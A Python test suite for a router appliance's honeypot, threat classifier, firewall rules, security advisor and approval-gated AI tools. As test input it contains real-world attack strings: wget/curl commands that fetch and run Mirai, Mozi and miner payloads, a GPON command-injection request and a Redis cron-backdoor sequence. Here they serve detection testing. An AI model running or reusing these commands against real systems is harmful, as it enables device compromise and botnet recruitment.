"""Honeypot (decoys, fake shell, analysis, storage, firewall rules), the security advisor with its Take-action
buttons, threat reports, and the AI tools that read and write them."""
import asyncio
import datetime
import json
import shutil
import socket
import subprocess
import threading
import time
from unittest import mock

from django.contrib.auth import get_user_model
from django.core.cache import cache
from django.test import TestCase

from apps.core.models import ApplianceSettings, Module
from apps.core.modules import invalidate
from apps.security.honeypot import analyse, server, store
from apps.security.honeypot.shell import FakeShell
from apps.security.models import Advice, BlockedHost, HoneypotSession, HoneypotSettings, SecurityEvent, ThreatReport
from apps.security.services import actions as A
from apps.security.services import advisor, report


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


class ShellTests(TestCase):
    def test_mirai_conversation_is_recorded_never_run(self):
        sh = FakeShell("root")
        self.assertEqual(sh.run("/bin/busybox ECCHI"), "ECCHI: applet not found\r\n")
        self.assertIn("tmpfs /tmp", sh.run("cat /proc/mounts"))
        self.assertEqual(sh.run(r"echo -e '\x41\x4b\x34\x37'"), "AK47\r\n")
        out = sh.run("cd /tmp; wget http://185.244.25.51/bins/mirai.arm7 -O dvrHelper; chmod 777 dvrHelper; ./dvrHelper")
        self.assertIn("dvrHelper", out)
        self.assertEqual(sh.urls, ["http://185.244.25.51/bins/mirai.arm7"])
        self.assertEqual(sh.downloads, [("wget", "http://185.244.25.51/bins/mirai.arm7", "dvrHelper")])
        sh.run("tftp -g -r mips 185.244.25.51")
        self.assertIn("tftp://185.244.25.51/mips", sh.urls)
        self.assertEqual(sh.cwd, "/tmp")
        self.assertIn("not found", sh.run("nmap 10.0.0.0/8"))
        sh.run("exit")
        self.assertTrue(sh.closed)


class ClassifyTests(TestCase):
    def test_what_they_wanted(self):
        bot = analyse.classify({"service": "telnet", "logins": [["root", "xc3511", True]],
                                "commands": ["enable", "wget http://1.2.3.4/x.arm7 -O x; chmod 777 x; ./x"],
                                "downloads": [["wget", "http://1.2.3.4/x.arm7", "x"]], "urls": ["http://1.2.3.4/x.arm7"]})
        self.assertEqual(bot["intents"], ["bruteforce", "botnet"])
        self.assertEqual(bot["severity"], 1)
        self.assertEqual(bot["iocs"]["ips"], ["1.2.3.4"])
        self.assertTrue(bot["verdict"].startswith("Recruiting a bot"))
        gpon = analyse.classify({"service": "http", "requests": [
            {"method": "POST", "path": "/GponForm/diag_Form?images/", "body": "dest_host=`busybox+wget+http://45.95.169.3/x.sh+-O+->/tmp/g`"}]})
        self.assertIn("web", gpon["intents"])
        self.assertIn("GPON", gpon["verdict"])
        self.assertEqual(gpon["iocs"]["urls"], ["http://45.95.169.3/x.sh"])        # URL-decoded first
        redis = analyse.classify({"service": "redis", "commands": ["CONFIG SET dir /var/spool/cron/",
                                                                    "SET x */1 * * * * curl -fsSL http://9.9.9.1/xmr.sh | sh"]})
        self.assertEqual(set(redis["intents"]), {"database", "backdoor", "miner"})
        wb = analyse.classify({"service": "winbox", "first_bytes": (b"\x68\x01..//flash/rw/store/user.dat").hex()})
        self.assertEqual(wb["intents"], ["router"])
        self.assertIn("CVE-2018-14847", wb["verdict"])
        self.assertEqual(analyse.classify({"service": "smb"})["intents"], ["worm"])
        self.assertEqual(analyse.classify({"service": "http", "requests": [{"method": "CONNECT", "path": "x:443"}]})["intents"], ["proxy"])
        self.assertEqual(analyse.classify({"service": "ssh"})["intents"], ["recon"])

    def test_exposure_checks_the_real_network(self):
        from apps.firewall.models import FirewallSettings, PortForward
        nothing = analyse.exposure(["web"])
        self.assertFalse(nothing[0]["exposed"])
        PortForward.objects.create(ext_port="8080", to_ip="192.168.1.50", to_port=80, proto="tcp")
        FirewallSettings.objects.update(wan_access=True)
        exp = analyse.exposure(["web", "bruteforce"])
        titles = " ".join(e["title"] for e in exp)
        self.assertIn("8080 → 192.168.1.50", titles)
        self.assertIn("open to the internet", titles)
        self.assertIn({"action": "posture_fix", "args": {"key": "mgmt_from_wan"},
                       "label": "Close the box's management to the internet"}, [a for e in exp for a in e["actions"]])


class DecoyTests(TestCase):
    """The decoys over real sockets: Telnet bot, web exploit, RouterOS API login, Redis, SSH with paramiko."""

    def setUp(self):
        self.ports = {k: free_port() for k in server.DECOYS}
        self.decoys = {k: {**d, "listen": self.ports[k]} for k, d in server.DECOYS.items()}
        p = mock.patch.dict(server.DECOYS, self.decoys)
        p.start()
        self.addCleanup(p.stop)
        self.got = []

    def _serve(self):
        hp = server.Honeypot(self.got.append, host="127.0.0.1")
        loop = asyncio.new_event_loop()
        ready = threading.Event()

        def go():
            asyncio.set_event_loop(loop)
            loop.run_until_complete(hp.start(["telnet", "http", "api", "redis", "winbox"]))
            ready.set()
            loop.run_forever()
        threading.Thread(target=go, daemon=True).start()
        ready.wait(5)
        self.addCleanup(lambda: loop.call_soon_threadsafe(loop.stop))

    def _talk(self, port, chunks, wait=0.25):
        s = socket.create_connection(("127.0.0.1", port), timeout=5)
        out = b""
        for c in chunks:
            time.sleep(wait)
            s.settimeout(0.5)
            try:
                out += s.recv(65536)
            except socket.timeout:
                pass
            s.sendall(c)
        time.sleep(wait)
        try:
            out += s.recv(65536)
        except (socket.timeout, ConnectionError):
            pass
        s.close()
        return out

    def _wait(self, n):
        for _ in range(60):
            if len(self.got) >= n:
                return
            time.sleep(0.05)

    def test_bots_meet_the_decoys(self):
        self._serve()
        out = self._talk(self.ports["telnet"], [b"root\r\n", b"wrong\r\n", b"admin\r\n", b"admin\r\n",
                                                b"/bin/busybox XYZZY\r\n", b"wget http://6.6.6.6/b.sh; sh b.sh\r\n", b"exit\r\n"])
        self.assertIn(b"XYZZY: applet not found", out)
        self.assertIn(b"Login incorrect", out)
        self._talk(self.ports["http"], [b"GET /shell?cd+/tmp;wget+http://7.7.7.7/Mozi.m HTTP/1.1\r\nHost: x\r\n"
                                        b"User-Agent: Hello, world\r\nConnection: close\r\n\r\n"])
        login = b"\x06/login\x0b=name=admin\x0f=password=12345\x00"
        reply = self._talk(self.ports["api"], [login])
        self.assertIn(b"invalid user name or password", reply)
        payload = b"*1\r\n$4\r\nPING\r\n*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n$16\r\n/var/spool/cron/\r\n"
        self.assertIn(b"+PONG", self._talk(self.ports["redis"], [payload]))
        self._wait(4)
        by = {d["service"]: d for d in self.got}
        self.assertEqual(by["telnet"]["logins"], [["root", "wrong", False], ["admin", "admin", True]])
        self.assertEqual(by["telnet"]["urls"], ["http://6.6.6.6/b.sh"])
        self.assertEqual(by["http"]["client"], "Hello, world")
        self.assertEqual(by["api"]["logins"], [["admin", "12345", False]])
        self.assertIn("CONFIG SET dir /var/spool/cron/", by["redis"]["commands"])
        # storing: a session, and a Shield event like any other attack
        for d in self.got:
            d["src_ip"] = "45.9.1.2"
            store.save(d)
        s = HoneypotSession.objects.get(service="telnet")
        self.assertEqual(s.intents, ["bruteforce", "botnet"])
        self.assertEqual(s.severity, 1)
        ev = SecurityEvent.objects.filter(source="honeypot")
        self.assertEqual(ev.count(), 4)
        self.assertIn("Honeypot: Recruiting a bot", " ".join(ev.values_list("category", flat=True)))
        self.assertEqual(HoneypotSession.objects.get(service="http").iocs["ips"], ["7.7.7.7"])

    def test_ssh_decoy(self):
        import paramiko
        with mock.patch.object(server.settings, "DATA_DIR", __import__("tempfile").mkdtemp()):
            ssh = server.SSHDecoy(self.got.append, host="127.0.0.1")
            ssh.start()
            self.addCleanup(ssh.stop)
            c = paramiko.SSHClient()
            c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            with self.assertRaises(paramiko.AuthenticationException):
                c.connect("127.0.0.1", self.ports["ssh"], username="root", password="123456", allow_agent=False,
                          look_for_keys=False, timeout=5)
            c = paramiko.SSHClient()
            c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            c.connect("127.0.0.1", self.ports["ssh"], username="root", password="root", allow_agent=False,
                      look_for_keys=False, timeout=5)
            _, o, _ = c.exec_command("uname -a; curl -s http://8.8.4.9/kinsing -o k; ./k stratum+tcp://pool:3333")
            self.assertIn(b"armv7l", o.read())
            c.close()
            self._wait(2)
        last = [d for d in self.got if d["commands"]][-1]
        self.assertIn("SSH-2.0-paramiko", last["client"])
        self.assertEqual(last["logins"][-1], ["root", "root", True])
        self.assertIn("miner", analyse.classify(last)["intents"])

    def test_scan_storms_are_counted_not_all_stored(self):
        cache.clear()
        with mock.patch.object(store, "RECON_PER_MINUTE", 3):
            for i in range(6):
                store.save({"service": "smb" if False else "ssh", "src_ip": f"5.5.5.{i}", "port": 22})
        self.assertEqual(HoneypotSession.objects.count(), 3)


class FirewallTests(TestCase):
    def test_decoy_ports_avoid_what_the_box_uses(self):
        from apps.core.services.config_builder import _honeypot_cfg, honeypot_ports
        Module.objects.update_or_create(key="security", defaults={"enabled": True})
        invalidate()
        HoneypotSettings.objects.create(enabled=True, on_wan=True, on_lan=True, services=["ssh", "http", "telnet", "api"])
        cfg = {"forwards": [{"ext_port": "8080"}], "mgmt": {"wan_access": True, "ports": [22, 80, 443], "ssh_port": 22},
               "link": {}, "hotspot": {"redirect_port": 8880}}
        hp = _honeypot_cfg(cfg)
        self.assertEqual(set(hp["wan"]), {"2222", "8081", "23", "2323", "8728"})    # 22/80 are the box's, 8080 a forward
        self.assertNotIn("8728", hp["lan"])                                      # the RouterOS API on the LAN is real
        self.assertNotIn("22", hp["lan"])
        self.assertIn("23", hp["lan"])
        from engine import nft
        from tests.test_engine import CFG
        text = nft.render({**CFG, "honeypot": hp})
        self.assertIn('tcp dport 23 counter redirect to :47023 comment "honeypot wan 23"', text)
        self.assertIn("fib daddr type local tcp dport 23 counter redirect to :47023", text)
        self.assertIn("add @hp_meter { ip saddr ct count over 8 } counter drop", text)
        # the decoys come before the hotspot's own redirect, so infected customers are caught too
        self.assertLess(text.index("honeypot lan 23"), text.index("tcp dport 80 counter redirect to :8880"))
        if shutil.which("nft"):
            r = subprocess.run(["nft", "-c", "-f", "-"], input=text, capture_output=True, text=True)
            if "Operation not permitted" not in r.stderr:
                self.assertEqual(r.returncode, 0, r.stderr)
        from apps.core.services.config_builder import build_bundle, build_cfg
        HoneypotSettings.objects.update(enabled=False)
        self.assertIn("systemctl disable --now ehs-honeypot", " ".join(build_bundle(build_cfg())["cmds"]))


class ActionTests(TestCase):
    def test_actions(self):
        from apps.network.models import NetworkSettings
        msg = A.run("dns_block", {"domains": ["xmr.c3pool-dl.top", "bad domain!", "evil.example"]}, by="boss")
        self.assertIn("xmr.c3pool-dl.top, evil.example", msg)
        self.assertIn("evil.example", NetworkSettings.get().blocked_domains)
        self.assertTrue(ApplianceSettings.get().config_dirty)
        self.assertEqual(A.run("dns_block", {"domains": ["evil.example"]}), "Already blocked.")
        msg = A.run("block_ip", {"ip": "45.9.1.2", "minutes": 60}, by="boss")
        self.assertIn("45.9.1.2 is blocked", msg)
        self.assertTrue(BlockedHost.objects.filter(ip="45.9.1.2", active=True, by="manual").exists())
        with self.assertRaises(A.ActionError):
            A.run("block_ip", {"ip": "not-an-ip"})
        with self.assertRaises(A.ActionError):
            A.run("block_ip", {"ip": "127.0.0.1"})                         # protected
        with self.assertRaises(A.ActionError):
            A.run("rm_rf", {})
        self.assertEqual(A.risk("block_ip", {"minutes": 60}), "low")
        self.assertEqual(A.risk("block_ip", {"minutes": 5000}), "high")
        self.assertEqual(A.risk("forward_off", {}), "high")
        self.assertEqual(A.risk("nope", {}), "high")
        self.assertIn("Honeypot on", A.run("honeypot_on", {}))
        self.assertTrue(HoneypotSettings.get().enabled)


def demo_threats(now):
    from apps.mikrotik.models import MikroTik
    for i in range(30):
        SecurityEvent.objects.create(ts=now - datetime.timedelta(minutes=i), src_ip="45.9.1.2", severity=2,
                                     category="Exploit", signature="x", dst_port=8291)
    for i in range(5):
        SecurityEvent.objects.create(ts=now - datetime.timedelta(minutes=i), src_ip="10.5.50.44", severity=2,
                                     category="Malware", signature="adware", direction="outbound")
    HoneypotSettings.objects.create(enabled=True)
    for i in range(3):
        HoneypotSession.objects.create(service="telnet", port=23, src_ip=f"9.9.9.{i}", intents=["bruteforce", "botnet"],
                                       severity=1, logins=[["root", "xc3511", True]], verdict="Recruiting a bot",
                                       iocs={"ips": ["185.244.25.51"], "domains": ["cnc.bad.example"]})
    Module.objects.update_or_create(key="mikrotik", defaults={"enabled": True})
    invalidate()
    return MikroTik.objects.create(name="EdgeShop", host="192.168.88.1", password="x", security={
        "at": now.isoformat(), "score": 20, "grade": "F", "version": "7.18.2",
        "findings": [{"key": "socks_on", "severity": 1, "level": "critical", "title": "SOCKS proxy is on", "category": "compromise",
                      "fix_label": "Turn SOCKS off", "safe": True, "detail": "x"},
                     {"key": "svc_telnet", "severity": 2, "level": "high", "title": "Telnet is on", "category": "services",
                      "fix_label": "Turn Telnet off", "safe": True, "detail": "x"}]})


class AdvisorTests(TestCase):
    def setUp(self):
        cache.clear()

    def test_scan_take_dedupe_close(self):
        from django.utils import timezone
        now = timezone.now()
        mt = demo_threats(now)
        r = advisor.scan(now)
        self.assertGreater(r["new"], 3)
        keys = set(Advice.objects.values_list("key", flat=True))
        for k in ("attacker:45.9.1.2", "inside:10.5.50.44", f"router-risk:{mt.pk}", "honeypot:botnet", "analytics-off"):
            self.assertIn(k, keys)
        bot = Advice.objects.get(key="honeypot:botnet")
        self.assertEqual(bot.kind, "warning")                          # Telnet is open on EdgeShop: exposed
        self.assertIn("EdgeShop: Telnet is on", bot.body)
        self.assertIn("xc3511", bot.body)
        labels = [a["label"] for a in bot.actions]
        self.assertIn("Block the download server 185.244.25.51 (box and routers, 24 h)", labels)
        self.assertIn("Turn Telnet off on EdgeShop", labels)
        # again: nothing doubles
        r2 = advisor.scan(now)
        self.assertEqual(r2["new"], 0)
        self.assertEqual(Advice.objects.filter(key="attacker:45.9.1.2").count(), 1)
        # press a button
        att = Advice.objects.get(key="attacker:45.9.1.2")
        msg = advisor.take(att, 0, by="boss")
        self.assertIn("45.9.1.2 is blocked", msg)
        att.refresh_from_db()
        self.assertEqual((att.status, att.closed_by), ("done", "boss"))
        self.assertTrue(att.actions[0]["done"])
        # dismissed: quiet for a week; gone: closed by the advisor
        inside = Advice.objects.get(key="inside:10.5.50.44")
        inside.status, inside.closed_at = "dismissed", now
        inside.save()
        advisor.scan(now)
        self.assertEqual(Advice.objects.filter(key="inside:10.5.50.44").count(), 1)
        HoneypotSession.objects.all().delete()
        advisor.scan(now)
        self.assertEqual(Advice.objects.get(key="honeypot:botnet").status, "done")

    def test_pages(self):
        from django.utils import timezone
        demo_threats(timezone.now())
        u = get_user_model().objects.create_superuser("boss", "b@x.gm", "pw")
        self.client.force_login(u)
        r = self.client.get("/security/advisor/")
        self.assertContains(r, "attacked 30 times")
        self.assertContains(r, "Take action" if False else "Block 45.9.1.2 for 24 h")
        a = Advice.objects.get(key="attacker:45.9.1.2")
        self.client.post("/security/advisor/", {"action": "take", "id": a.pk, "i": 0})
        self.assertTrue(BlockedHost.objects.filter(ip="45.9.1.2").exists())
        self.client.post("/security/advisor/", {"action": "note", "kind": "warning", "severity": 2, "title": "Gate code",
                                                "body": "Change **it**"})
        self.assertContains(self.client.get("/security/advisor/"), "<b>it</b>")
        hp = self.client.get("/security/honeypot/")
        self.assertContains(hp, "Recruiting a bot")
        self.assertContains(hp, "xc3511")
        s = HoneypotSession.objects.first()
        self.assertContains(self.client.get(f"/security/honeypot/{s.pk}/"), "Are you exposed?")
        self.client.post("/security/honeypot/", {"action": "save", "enabled": "on", "on_wan": "on", "svc_telnet": "on"})
        self.assertEqual(HoneypotSettings.get().services, ["telnet"])
        self.client.post("/security/honeypot/", {"action": "take", "a": "dns_block", "args": json.dumps({"domains": ["cnc.bad.example"]})})
        from apps.network.models import NetworkSettings
        self.assertIn("cnc.bad.example", NetworkSettings.get().blocked_domains)


class ReportTests(TestCase):
    def test_draft_html_pdf(self):
        from django.utils import timezone
        demo_threats(timezone.now())
        r = report.draft(168, by="boss")
        for h in ("## Summary", "## Who attacked, and how", "## What the honeypot learned", "## Your exposure",
                  "## What was done", "## Recommendations"):
            self.assertIn(h, r.body)
        self.assertIn("45.9.1.2", r.body)
        self.assertIn("`root / xc3511`", r.body)
        self.assertIn("EdgeShop", r.body)
        self.assertEqual(r.stats["level"], "serious")
        self.assertIn("<h3>Summary</h3>", report.html(r))
        self.assertTrue(report.pdf(r).startswith(b"%PDF"))
        u = get_user_model().objects.create_superuser("boss", "b@x.gm", "pw")
        self.client.force_login(u)
        resp = self.client.post("/security/reports/", {"hours": "24"})
        new = ThreatReport.objects.order_by("-created").first()
        self.assertRedirects(resp, f"/security/reports/{new.pk}/", fetch_redirect_response=False)
        self.assertContains(self.client.get(f"/security/reports/{new.pk}/"), "Who attacked")
        self.assertEqual(self.client.get(f"/security/reports/{new.pk}/?format=pdf")["Content-Type"], "application/pdf")
        self.client.post(f"/security/reports/{new.pk}/", {"action": "save", "title": "Weekly", "body": "## One\nhello"})
        self.assertEqual(ThreatReport.objects.get(pk=new.pk).title, "Weekly")


class AiToolTests(TestCase):
    def test_tools_and_policy(self):
        from apps.ai import tools as T
        from apps.ai.models import AiSettings, Conversation
        from apps.ai.services import execute_tool
        from django.utils import timezone
        demo_threats(timezone.now())
        ctx = {}
        self.assertIn("error", T.REGISTRY["traffic_summary"].fn(ctx))            # analytics off
        tm = T.REGISTRY["threat_map"].fn(ctx, hours=24)
        self.assertEqual(tm["attackers"][0]["ip"], "45.9.1.2")
        hp = T.REGISTRY["honeypot_sessions"].fn(ctx, hours=24)
        self.assertEqual(hp["total"], 3)
        self.assertEqual(T.REGISTRY["router_security"].fn(ctx)["routers"][0]["grade"], "F")
        res = T.REGISTRY["record_note"].fn(ctx, kind="warning", title="Botnet at the door", body="**3** bots",
                                           severity=2, steps=["Block it"],
                                           actions=[{"action": "block_ip", "args": {"ip": "9.9.9.1"}, "label": "Block"},
                                                    {"action": "format_disk", "args": {}}])
        a = Advice.objects.get(pk=res["id"])
        self.assertEqual((a.source, a.kind, len(a.actions)), ("ai", "warning", 1))        # unknown actions dropped
        rep = T.REGISTRY["save_report"].fn({"conversation": "abc"}, title="Week", body="## Summary\nquiet", hours=168)
        self.assertEqual(ThreatReport.objects.get(pk=rep["id"]).source, "ai")
        # under "approve", record_note/save_report run (they change nothing); take_action waits for an admin
        s = AiSettings.get()
        s.action_mode = "approve"
        conv = Conversation.objects.create(title="t")
        out = execute_tool(T.REGISTRY["take_action"], {"action": "block_ip", "args": {"ip": "9.9.9.9"}}, {}, s, True, conv=conv)
        self.assertEqual(out["status"], "waiting_for_approval")
        self.assertFalse(BlockedHost.objects.filter(ip="9.9.9.9").exists())
        s.action_mode = "auto"
        out = execute_tool(T.REGISTRY["take_action"], {"action": "block_ip", "args": {"ip": "9.9.9.9", "minutes": 60}}, {}, s, True)
        self.assertTrue(out["ok"])
        out = execute_tool(T.REGISTRY["take_action"], {"action": "forward_off", "args": {"id": "x"}}, {}, s, True, conv=conv)
        self.assertEqual(out["status"], "waiting_for_approval")                     # high risk: always asks
        s.action_mode = "off"
        self.assertIn("record_note", [t.name for t in T.available("off")])
        self.assertNotIn("take_action", [t.name for t in T.available("off")])


class AiFlowTests(TestCase):
    """'Ask the AI to study the network' and 'let the AI write the report', with a stand-in model."""

    def setUp(self):
        from apps.ai.models import AiSettings
        AiSettings.objects.create(enabled=True, provider="ollama", model="stand-in", action_mode="approve")

    def _model(self, calls):
        replies = iter([{"text": "", "tool_calls": [c], "usage": {"in": 10, "out": 10}, "stop": "tool"} for c in calls]
                       + [{"text": "Done.", "tool_calls": [], "usage": {"in": 5, "out": 5}, "stop": "end"}])
        return mock.patch("apps.ai.llm.chat", side_effect=lambda *a, **k: next(replies))

    def test_ai_studies_and_writes(self):
        from apps.ai import services
        from apps.ai.models import ActionProposal
        from django.utils import timezone
        demo_threats(timezone.now())
        with mock.patch("apps.ai.tasks.chat_turn.delay"):
            conv = services.advise()
        calls = [{"id": "1", "name": "threat_map", "args": {"hours": 24}},
                 {"id": "2", "name": "record_note", "args": {"kind": "warning", "severity": 2, "title": "Mirai is knocking",
                                                             "body": "3 bots logged in with **xc3511**.",
                                                             "steps": ["Turn Telnet off on EdgeShop"],
                                                             "actions": [{"action": "block_ip", "args": {"ip": "185.244.25.51"},
                                                                          "label": "Block the bot server"}]}},
                 {"id": "3", "name": "take_action", "args": {"action": "block_ip", "args": {"ip": "185.244.25.51"}}}]
        with self._model(calls):
            text = services.run_turn(conv)
        self.assertEqual(text, "Done.")
        note = Advice.objects.get(source="ai")
        self.assertEqual((note.title, note.actions[0]["label"]), ("Mirai is knocking", "Block the bot server"))
        self.assertEqual(ActionProposal.objects.get().tool, "take_action")         # waits for an admin
        self.assertFalse(BlockedHost.objects.filter(ip="185.244.25.51").exists())
        with mock.patch("apps.ai.tasks.chat_turn.delay"):
            conv = services.write_report(hours=24)
        with self._model([{"id": "4", "name": "save_report", "args": {"title": "AI week", "body": "## Summary\nCalm.", "hours": 24}}]):
            services.run_turn(conv)
        r = ThreatReport.objects.get(source="ai")
        self.assertEqual((r.title, r.ai_conversation), ("AI week", str(conv.pk)))
